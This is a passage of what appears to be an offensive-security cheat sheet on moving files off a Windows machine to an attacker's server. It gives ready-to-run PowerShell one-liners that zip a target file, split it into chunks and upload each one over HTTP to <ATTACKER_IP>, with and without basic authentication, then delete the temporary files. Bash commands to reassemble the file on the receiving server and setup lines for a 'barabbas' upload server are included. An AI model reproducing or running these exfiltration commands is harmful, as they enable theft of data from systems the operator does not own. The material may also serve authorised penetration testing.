md5; Remove-Item $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

### HTTP; authentication

1. [SERVER] - setup web server
```
sudo su
barabbas -de -p <PORT>
```
2. [CLIENT] - upload file
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; $USERNAME="<USERNAME>"; $PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; $URI="http://$IP`:$PORT/"; $curr_dir=$pwd; $b64_enc_up=[System.Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes("$USERNAME`:$PASSWORD")); mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); $webClient=(New-Object System.Net.WebClient); $webClient.Headers.Add("Authorization", "Basic $b64_enc_up"); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); $output=([System.Text.Encoding]::ASCII.GetString($webClient.UploadFile($URI, "POST", $outfile))); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

### HTTP; no authentication

1. [SERVER] - setup web server
```
sudo su
barabbas -da -de -p <PORT>
```
2. [CLIENT] - upload file
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; $URI="http://$IP`:$PORT/"; $curr_dir=$pwd; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $marker=(-join(((48..57)+(97..102))*80 | Get-Random -Count 64 | %{[char]$_})); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); $webClient=(New-Object System.Net.WebClient); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); $output=([System.Text.Encoding]::ASCII.GetString($webClient.UploadFile($URI, "POST", $outfile))); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```